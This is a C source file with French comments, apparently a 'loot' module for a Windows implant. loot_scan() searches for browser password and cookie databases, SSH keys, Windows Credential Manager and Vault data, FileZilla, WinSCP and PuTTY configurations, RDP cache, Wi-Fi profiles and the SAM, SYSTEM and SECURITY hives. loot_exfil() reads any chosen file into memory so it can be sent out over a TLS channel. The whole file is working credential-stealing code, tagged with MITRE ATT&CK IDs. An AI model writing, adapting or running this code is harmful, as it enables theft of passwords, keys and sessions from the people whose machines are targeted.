/*
 * loot.c — Localisation et exfiltration de fichiers sensibles
 *
 * MITRE ATT&CK :
 *   T1005  — Data from Local System
 *   T1555  — Credentials from Password Stores
 *   T1555.003 — Credentials from Web Browsers
 *
 * loot_scan() parcourt les emplacements connus de credentials sur
 * Windows (navigateurs, SSH, Credential Manager, etc.) et retourne
 * un rapport texte listant les fichiers trouves avec leur taille.
 *
 * loot_exfil() lit un fichier quelconque en memoire pour
 * exfiltration via le protocole FILE: du canal TLS.
 */

#include <windows.h>

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "loot.h"

#define LOOT_MAX_PATH   1024
#define LOOT_REPORT_SZ  (32 * 1024)
#define LOOT_MAX_FILE   (16 * 1024 * 1024)

/* Cible de scan : variable d'environnement + sous-chemin */
typedef struct {
    const char *category;
    const char *env_var;
    const char *subpath;
    int         is_dir;
} loot_target_t;

static const loot_target_t targets[] = {
    /* --- Navigateurs (T1555.003) --- */
    {"Chrome Login Data",    "LOCALAPPDATA",
     "\\Google\\Chrome\\User Data\\Default\\Login Data", 0},
    {"Chrome Cookies",       "LOCALAPPDATA",
     "\\Google\\Chrome\\User Data\\Default\\Network\\Cookies", 0},
    {"Chrome Local State",   "LOCALAPPDATA",
     "\\Google\\Chrome\\User Data\\Local State", 0},
    {"Edge Login Data",      "LOCALAPPDATA",
     "\\Microsoft\\Edge\\User Data\\Default\\Login Data", 0},
    {"Edge Cookies",         "LOCALAPPDATA",
     "\\Microsoft\\Edge\\User Data\\Default\\Network\\Cookies", 0},
    {"Firefox profiles",     "APPDATA",
     "\\Mozilla\\Firefox\\Profiles", 1},

    /* --- SSH (T1552.004) --- */
    {"SSH keys",             "USERPROFILE", "\\.ssh", 1},

    /* --- Credential Manager (T1555.004) --- */
    {"Windows Credentials",  "LOCALAPPDATA",
     "\\Microsoft\\Credentials", 1},
    {"Windows Vault",        "LOCALAPPDATA",
     "\\Microsoft\\Vault", 1},

    /* --- Outils tiers --- */
    {"FileZilla sites",      "APPDATA",
     "\\FileZilla\\sitemanager.xml", 0},
    {"FileZilla recent",     "APPDATA",
     "\\FileZilla\\recentservers.xml", 0},
    {"WinSCP config",        "APPDATA", "\\WinSCP.ini", 0},
    {"PuTTY sessions",       "USERPROFILE", "\\.putty", 1},

    /* --- RDP (T1021.001) --- */
    {"RDP cache",            "LOCALAPPDATA",
     "\\Microsoft\\Terminal Server Client\\Cache", 1},

    /* --- Wi-Fi (T1040 / T1552.001) --- */
    {"WiFi profiles",        "ALLUSERSPROFILE",
     "\\Microsoft\\Wlansvc\\Profiles\\Interfaces", 1},

    {NULL, NULL, NULL, 0}
};

/* Construit le chemin complet a partir d'une variable d'environnement
 * et d'un sous-chemin. Retourne 1 si OK, 0 si echec. */
static int build_path(char *dest, size_t dest_sz,
                      const char *env_var, const char *subpath) {
    char env_val[LOOT_MAX_PATH];
    DWORD n = GetEnvironmentVariableA(env_var, env_val, sizeof(env_val));
    if (n == 0 || n >= sizeof(env_val))
        return 0;
    int w = snprintf(dest, dest_sz, "%s%s", env_val, subpath);
    return (w > 0 && (size_t)w < dest_sz);
}

/* Ajoute un fichier trouve au rapport (chemin + taille) */
static int append_file_entry(char *report, int pos, int max,
                             const char *path) {
    HANDLE hf = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                            OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE)
        return pos;
    LARGE_INTEGER sz;
    GetFileSizeEx(hf, &sz);
    CloseHandle(hf);
    int w = snprintf(report + pos, max - pos,
                     "    %s (%llu bytes)\r\n",
                     path, (unsigned long long)sz.QuadPart);
    return (w > 0) ? pos + w : pos;
}

/* Liste les fichiers d'un repertoire et les ajoute au rapport */
static int append_dir_entries(char *report, int pos, int max,
                              const char *dir_path) {
    char pattern[LOOT_MAX_PATH];
    WIN32_FIND_DATAA fd;
    int count = 0;

    snprintf(pattern, sizeof(pattern), "%s\\*", dir_path);
    HANDLE hFind = FindFirstFileA(pattern, &fd);
    if (hFind == INVALID_HANDLE_VALUE)
        return pos;

    do {
        if (fd.cFileName[0] == '.' &&
            (fd.cFileName[1] == '\0' ||
             (fd.cFileName[1] == '.' && fd.cFileName[2] == '\0')))
            continue;

        char full[LOOT_MAX_PATH];
        snprintf(full, sizeof(full), "%s\\%s", dir_path, fd.cFileName);

        LARGE_INTEGER sz;
        sz.LowPart  = fd.nFileSizeLow;
        sz.HighPart = fd.nFileSizeHigh;

        const char *type = (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)
                               ? "dir" : "file";
        int w = snprintf(report + pos, max - pos,
                         "    %s (%s, %llu bytes)\r\n",
                         full, type, (unsigned long long)sz.QuadPart);
        if (w > 0)
            pos += w;
        count++;
        if (count >= 50)
            break;
    } while (FindNextFileA(hFind, &fd));

    FindClose(hFind);
    return pos;
}

char *loot_scan(void) {
    char *report = (char *)malloc(LOOT_REPORT_SZ);
    if (!report)
        return NULL;

    int pos = 0;
    int max = LOOT_REPORT_SZ - 4;

    pos += snprintf(report + pos, max - pos,
                    "[loot] Scan des fichiers sensibles — "
                    "MITRE T1005/T1555\r\n\r\n");

    int total_found = 0;

    for (int i = 0; targets[i].category != NULL; i++) {
        char path[LOOT_MAX_PATH];
        if (!build_path(path, sizeof(path),
                        targets[i].env_var, targets[i].subpath))
            continue;

        DWORD attrs = GetFileAttributesA(path);
        if (attrs == INVALID_FILE_ATTRIBUTES)
            continue;

        int w = snprintf(report + pos, max - pos,
                         "[+] %s\r\n", targets[i].category);
        if (w > 0)
            pos += w;

        if (targets[i].is_dir)
            pos = append_dir_entries(report, pos, max, path);
        else
            pos = append_file_entry(report, pos, max, path);

        pos += snprintf(report + pos, max - pos, "\r\n");
        total_found++;
    }

    /* SAM / SYSTEM / SECURITY (admin uniquement) */
    {
        const char *sys_files[] = {
            "C:\\Windows\\System32\\config\\SAM",
            "C:\\Windows\\System32\\config\\SYSTEM",
            "C:\\Windows\\System32\\config\\SECURITY",
            NULL
        };
        int found_sys = 0;
        for (int i = 0; sys_files[i]; i++) {
            HANDLE hf = CreateFileA(sys_files[i], GENERIC_READ,
                                    FILE_SHARE_READ, NULL, OPEN_EXISTING,
                                    FILE_ATTRIBUTE_NORMAL, NULL);
            if (hf != INVALID_HANDLE_VALUE) {
                if (!found_sys) {
                    int w = snprintf(report + pos, max - pos,
                                     "[+] SAM/SYSTEM (admin access!)\r\n");
                    if (w > 0) pos += w;
                    found_sys = 1;
                }
                LARGE_INTEGER sz;
                GetFileSizeEx(hf, &sz);
                CloseHandle(hf);
                int w = snprintf(report + pos, max - pos,
                                 "    %s (%llu bytes)\r\n",
                                 sys_files[i],
                                 (unsigned long long)sz.QuadPart);
                if (w > 0) pos += w;
                total_found++;
            }
        }
        if (found_sys)
            pos += snprintf(report + pos, max - pos, "\r\n");
    }

    if (total_found == 0) {
        pos += snprintf(report + pos, max - pos,
                        "[-] Aucun fichier sensible trouve\r\n");
    } else {
        pos += snprintf(report + pos, max - pos,
                        "[*] %d categorie(s) trouvee(s). "
                        "Utilisez loot_exfil <chemin> pour exfiltrer.\r\n",
                        total_found);
    }

    report[pos] = '\0';
    return report;
}

unsigned char *loot_exfil(const char *path, long *out_size,
                          const char **out_msg) {
    static const char *err_open  = "[loot] cannot open file\r\n";
    static const char *err_big   = "[loot] file too large (>16 MB)\r\n";
    static const char *err_alloc = "[loot] out of memory\r\n";
    static const char *err_read  = "[loot] read error\r\n";

    HANDLE hf;
    LARGE_INTEGER fsize;
    unsigned char *data;
    DWORD bytes_read;

    *out_size = 0;

    hf = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                     OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE) {
        *out_msg = err_open;
        return NULL;
    }

    if (!GetFileSizeEx(hf, &fsize) || fsize.QuadPart <= 0) {
        CloseHandle(hf);
        *out_msg = err_open;
        return NULL;
    }
    if (fsize.QuadPart > LOOT_MAX_FILE) {
        CloseHandle(hf);
        *out_msg = err_big;
        return NULL;
    }

    data = (unsigned char *)malloc((size_t)fsize.QuadPart);
    if (!data) {
        CloseHandle(hf);
        *out_msg = err_alloc;
        return NULL;
    }

    if (!ReadFile(hf, data, (DWORD)fsize.QuadPart, &bytes_read, NULL) ||
        bytes_read != (DWORD)fsize.QuadPart) {
        CloseHandle(hf);
        free(data);
        *out_msg = err_read;
        return NULL;
    }
    CloseHandle(hf);

    *out_size = (long)fsize.QuadPart;
    *out_msg = NULL;
    return data;
}
